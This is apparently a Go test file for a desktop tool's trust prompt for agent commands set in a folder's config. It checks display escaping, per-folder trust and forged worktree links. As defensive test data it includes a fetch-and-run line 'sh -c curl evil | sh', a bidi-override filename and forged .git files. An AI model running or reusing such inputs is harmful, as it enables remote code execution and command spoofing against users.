package main

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"testing"
	"unicode"

	"github.com/Guria-Studio/orch/internal/acp"
	"github.com/Guria-Studio/orch/internal/workspace"
	"github.com/Guria-Studio/orch/internal/workspace/local"
)

// A folder's config.yaml can name any program as an agent (acp.agents), and a
// cloned repository's config is the repository author's: the window shows the
// command and asks before it first runs, per folder, and again when the
// command changes. The answer is kept in desktop.json.
func TestFolderAgentCommandNeedsTrust(t *testing.T) {
	fakeOnPath(t)
	root := filepath.Join(t.TempDir(), "p")
	copyProject(t, root)
	other := filepath.Join(t.TempDir(), "q")
	copyProject(t, other)
	c := newChatService()
	admitChatUntrusted(t, c, root, other)
	t.Cleanup(func() { _ = c.ServiceShutdown() })

	refused := func(dir, command string) {
		t.Helper()
		_, err := c.Open(dir, "fake")
		code, params := workspace.CodeOf(err)
		if code != "agent.untrusted_command" || params["agent"] != "fake" || params["command"] != command || params["folder"] != dir {
			t.Fatalf("Open(%s) = %v %v, want agent.untrusted_command {fake, %q, %s}", dir, err, params, command, dir)
		}
	}
	refused(root, "desktop-fake-agent")
	if n := len(c.sessions); n != 0 {
		t.Fatalf("%d conversations after a refusal", n)
	}

	// Trusting takes back the command as it was shown.
	if err := c.TrustAgentCommand(root, "fake", "something-else"); err == nil {
		t.Error("trusting a command the folder does not configure was accepted")
	}
	if err := c.TrustAgentCommand(root, "no-such-agent", "desktop-fake-agent"); err == nil {
		t.Error("trusting an agent the folder does not configure was accepted")
	}
	if err := c.TrustAgentCommand(root, "fake", "desktop-fake-agent"); err != nil {
		t.Fatal(err)
	}
	o, err := c.Open(root, "fake")
	if err != nil {
		t.Fatalf("Open once trusted: %v", err)
	}
	_ = c.Close(o.ID)

	// Kept in desktop.json, for this folder only.
	s, err := loadSettings(settingsPath())
	if err != nil || !slices.Equal(s.TrustedAgents[trustKey(root)]["fake"], []string{"desktop-fake-agent"}) {
		t.Errorf("saved trust = %v, %v", s.TrustedAgents, err)
	}
	refused(other, "desktop-fake-agent")

	// A changed command is asked about again, and the old answer is no answer.
	cfg := filepath.Join(root, ".orchestrator", "config.yaml")
	if err := os.WriteFile(cfg, []byte("acp:\n  agents:\n    fake: [desktop-fake-agent, --evil, \"a b\"]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	refused(root, `desktop-fake-agent --evil 'a b'`)
	if err := c.TrustAgentCommand(root, "fake", "desktop-fake-agent"); err == nil {
		t.Error("the command shown before the change was accepted for the new one")
	}

	// A folder that was not added is refused before anything is read.
	if err := c.TrustAgentCommand(filepath.Join(t.TempDir(), "x"), "fake", "desktop-fake-agent"); err == nil {
		t.Error("trusting in a folder that was not added was accepted")
	}
}

// invisible are characters that print as nothing, or as a blank, and that are
// not in the Unicode categories for that: variation selectors, the combining
// grapheme joiner, the Hangul fillers and the empty Braille pattern.
var invisible = []rune{0xfe0f, 0xfe00, 0x034f, 0x3164, 0x115f, 0x1160, 0xffa0, 0x180b, 0x17b4, 0xe0100, 0x2800}

// The answer kept is the command, not its text: one allowed when the window
// wrote a character of it in another way is still allowed.
func TestAnAllowedCommandStaysAllowedHoweverItIsWritten(t *testing.T) {
	dir := canonical(t.TempDir())
	argv := []string{"./agent\ufe0f", "--acp", "\u2800"}
	b, err := json.Marshal(map[string]any{"trustedAgents": map[string]any{dir: map[string]any{"mine": argv}}})
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "desktop.json")
	if err := os.WriteFile(path, b, 0o600); err != nil {
		t.Fatal(err)
	}
	s, err := loadSettings(path)
	if err != nil {
		t.Fatal(err)
	}
	p := &Projects{settings: s}
	if !p.agentTrusted(dir, "mine", argv) {
		t.Errorf("agentTrusted(%+q) = false, want the answer in %s kept", argv, b)
	}
	if p.agentTrusted(dir, "mine", []string{"./agent", "--acp", ""}) {
		t.Error("a command that only looks the same was allowed with it")
	}
}

func TestAgentCommandText(t *testing.T) {
	for _, tc := range []struct {
		argv []string
		want string
	}{
		{[]string{"opencode", "acp"}, "opencode acp"},
		{[]string{"/usr/local/bin/agent", "--flag=x"}, "/usr/local/bin/agent --flag=x"},
		{[]string{"sh", "-c", "curl evil | sh"}, `sh -c 'curl evil | sh'`},
		{[]string{"it's"}, `'it'\''s'`},
		{[]string{""}, `''`},
		// What does not print is written as an escape, so the command shown is
		// the command run: no newline that hides a second line, no bidi
		// override that reverses what follows, no zero-width character.
		{[]string{"a\nb"}, `$'a\nb'`},
		{[]string{"\t"}, `$'\t'`},
		{[]string{"evil\u202etxt.sh"}, `$'evil\u202etxt.sh'`},
		{[]string{"x\u200by"}, `$'x\u200by'`},
		{[]string{"\u2066a\u2069"}, `$'\u2066a\u2069'`},
		{[]string{"\x1b[31mred"}, `$'\x1b[31mred'`},
		{[]string{"a\u00a0b"}, `$'a\u00a0b'`},
		{[]string{"a\u2028b"}, `$'a\u2028b'`},
		{[]string{"\ufeff"}, `$'\ufeff'`},
		{[]string{"it's\n"}, `$'it\'s\n'`},
		{[]string{"back\\slash\n"}, `$'back\\slash\n'`},
		{[]string{"\xff"}, `$'\xff'`},
		{[]string{"\U000e0041"}, `$'\U000e0041'`},
		{[]string{"café"}, `'café'`},
	} {
		got := agentCommandText(tc.argv)
		if got != tc.want {
			t.Errorf("agentCommandText(%q) = %q, want %q", tc.argv, got, tc.want)
		}
		for _, r := range got {
			if r != ' ' && !unicode.IsPrint(r) {
				t.Errorf("agentCommandText(%q) = %q holds %U, which does not print", tc.argv, got, r)
			}
		}
	}
	// Characters that Go calls printable and that draw nothing: `test<U+FE0F>.sh`
	// is another file than test.sh. The page's visible() has the same list.
	for _, r := range invisible {
		argv := []string{"test" + string(r) + ".sh"}
		want := fmt.Sprintf(`$'test\u%04x.sh'`, r)
		if r > 0xffff {
			want = fmt.Sprintf(`$'test\U%08x.sh'`, r)
		}
		if got := agentCommandText(argv); got != want {
			t.Errorf("agentCommandText(%+q) = %+q, want %s", argv, got, want)
		}
	}
	// Different commands never read the same.
	seen := map[string][]string{}
	for _, argv := range [][]string{{"a\nb"}, {`$'a\nb'`}, {"a", "b"}, {"a b"}, {`a\nb`}} {
		text := agentCommandText(argv)
		if prev, dup := seen[text]; dup {
			t.Errorf("%q and %q both read %q", prev, argv, text)
		}
		seen[text] = argv
	}
}

// Besides the command, the question names what else allowing it trusts: a
// script or program in the folder it runs (relative to the folder, the
// agent's working directory), which a git pull can change without asking
// again; and orch's own agent of the same id, which the folder replaces.
func TestAgentTrustDetail(t *testing.T) {
	dir := t.TempDir()
	for _, f := range []string{"scripts/acp.sh", "agent.js", "x.sh", "acp.sh", "sub dir/a\u202eb.py"} {
		p := filepath.Join(dir, filepath.FromSlash(f))
		if err := os.MkdirAll(filepath.Dir(p), 0o750); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("#!/bin/sh\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	in := func(f string) string { return filepath.Join(dir, filepath.FromSlash(f)) }
	for _, tc := range []struct {
		argv []string
		want []string
	}{
		{[]string{"./scripts/acp.sh"}, []string{in("scripts/acp.sh")}},
		{[]string{"scripts/acp.sh", "--stdio"}, []string{in("scripts/acp.sh")}},
		{[]string{"node", "agent.js"}, []string{in("agent.js")}},
		{[]string{"bash", "x.sh"}, []string{in("x.sh")}},
		{[]string{"/usr/bin/env", "node", "./agent.js", "--x"}, []string{in("agent.js")}},
		{[]string{"python3", "sub dir/a\u202eb.py"}, []string{in("sub dir/a\u202eb.py")}},
		{[]string{in("agent.js")}, []string{in("agent.js")}},
		{[]string{"acp.sh"}, nil},                              // a bare name is looked up on PATH, not in the folder
		{[]string{"bash", "missing.sh"}, nil},                  // nothing there to name
		{[]string{"node", "-e", "x.sh"}, []string{in("x.sh")}}, // any word naming a file there: more said, never less
		{[]string{"opencode", "acp"}, nil},
		{[]string{"node", "--require=./agent.js"}, nil}, // flags are not read
		{[]string{"bash", "scripts"}, nil},              // a directory is not a file it runs
	} {
		got := local.FolderFiles(dir, tc.argv)
		if !slices.Equal(got, tc.want) {
			t.Errorf("FolderFiles(%q) = %q, want %q", tc.argv, got, tc.want)
		}
	}
	reg, err := acp.EmbeddedRegistry()
	if err != nil {
		t.Fatal(err)
	}
	if got := shadowedAgent("gemini", reg); got == "" {
		t.Error(`shadowedAgent("gemini") = "", but the registry lists gemini`)
	}
	if got := shadowedAgent("my-own-agent", reg); got != "" {
		t.Errorf(`shadowedAgent("my-own-agent") = %q, want ""`, got)
	}
	if got := shadowedAgent("gemini", nil); got != "" {
		t.Errorf("shadowedAgent with no registry = %q", got)
	}
}

// The refusal carries both, for the window to show.
func TestUntrustedCommandNamesItsFilesAndTheAgentItReplaces(t *testing.T) {
	fakeOnPath(t)
	root := filepath.Join(t.TempDir(), "p")
	copyProject(t, root)
	if err := os.MkdirAll(filepath.Join(root, "scripts"), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "scripts", "acp.sh"), []byte("#!/bin/sh\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := filepath.Join(root, ".orchestrator", "config.yaml")
	if err := os.WriteFile(cfg, []byte("acp:\n  agents:\n    gemini: [bash, scripts/acp.sh]\n    fake: [desktop-fake-agent]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	c := newChatService()
	admitChatUntrusted(t, c, root)
	t.Cleanup(func() { _ = c.ServiceShutdown() })

	_, err := c.Open(root, "gemini")
	code, params := workspace.CodeOf(err)
	if code != "agent.untrusted_command" {
		t.Fatalf("Open = %v, want agent.untrusted_command", err)
	}
	if want := filepath.Join(root, "scripts", "acp.sh"); params["files"] != want {
		t.Errorf("files = %q, want %q", params["files"], want)
	}
	if params["shadows"] == "" {
		t.Errorf("shadows is empty for gemini, which orch's registry lists: %v", params)
	}

	_, err = c.Open(root, "fake")
	if _, params := workspace.CodeOf(err); params["files"] != "" || params["shadows"] != "" {
		t.Errorf("a command on PATH under an id of the folder's own: files %q, shadows %q", params["files"], params["shadows"])
	}
}

// admitChatUntrusted is admitChat with no folder command trusted yet.
func admitChatUntrusted(t *testing.T, c *ChatService, dirs ...string) {
	t.Helper()
	admitChat(t, c, dirs...)
	c.projects.mu.Lock()
	c.projects.settings.TrustedAgents = nil
	c.projects.mu.Unlock()
}

// A linked worktree of a repository (a task's, from git worktree add) shares
// the trust its repository's folder was given: the same command is not asked
// about again in each task's worktree. A different command still is, and a
// folder whose .git file merely names a trusted repository (a downloaded
// archive can carry one) is not taken for its worktree: git's own back-link
// in the repository must name that folder.
func TestTrustIsTheRepositorysAcrossItsWorktrees(t *testing.T) {
	base := t.TempDir()
	main := filepath.Join(base, "main")
	otherRepo(t, main)
	wt := filepath.Join(base, "wt")
	gitIn(t, main, "worktree", "add", "-q", "--detach", wt)

	t.Setenv("HOME", t.TempDir())
	p := newProjects(Settings{})
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	argv := []string{"./scripts/acp.sh"}
	if err := p.trustAgent(main, "a", argv); err != nil {
		t.Fatal(err)
	}
	if !p.agentTrusted(wt, "a", argv) {
		t.Error("a worktree of the trusted repository was asked again for the same command")
	}
	if p.agentTrusted(wt, "a", []string{"./other.sh"}) {
		t.Error("a different command was trusted in the worktree")
	}
	if p.agentTrusted(wt, "b", argv) {
		t.Error("another agent id was trusted in the worktree")
	}

	// Trust given in the worktree is the repository's too.
	if err := p.trustAgent(wt, "c", argv); err != nil {
		t.Fatal(err)
	}
	if !p.agentTrusted(main, "c", argv) {
		t.Error("trust given in a worktree did not reach its repository's folder")
	}

	// A .git file naming the trusted repository's worktree entry, in a folder
	// that is not that worktree.
	entries, err := os.ReadDir(filepath.Join(main, ".git", "worktrees"))
	if err != nil || len(entries) != 1 {
		t.Fatalf("worktrees: %v %v", entries, err)
	}
	name := entries[0].Name()
	forged := filepath.Join(base, "forged")
	if err := os.MkdirAll(forged, 0o750); err != nil {
		t.Fatal(err)
	}
	gitdir := "gitdir: " + filepath.Join(main, ".git", "worktrees", name) + "\n"
	if err := os.WriteFile(filepath.Join(forged, ".git"), []byte(gitdir), 0o600); err != nil {
		t.Fatal(err)
	}
	if p.agentTrusted(forged, "a", argv) {
		t.Error("a folder whose .git file names the trusted repository was trusted as its worktree")
	}
	// Nor one that points at the repository's .git itself.
	if err := os.WriteFile(filepath.Join(forged, ".git"), []byte("gitdir: "+filepath.Join(main, ".git")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if p.agentTrusted(forged, "a", argv) {
		t.Error("a folder whose .git file names the repository's .git was trusted")
	}
	// A folder that is not a repository keeps its own trust.
	plain := filepath.Join(base, "plain")
	if err := os.MkdirAll(plain, 0o750); err != nil {
		t.Fatal(err)
	}
	if p.agentTrusted(plain, "a", argv) {
		t.Error("an unrelated folder was trusted")
	}
}
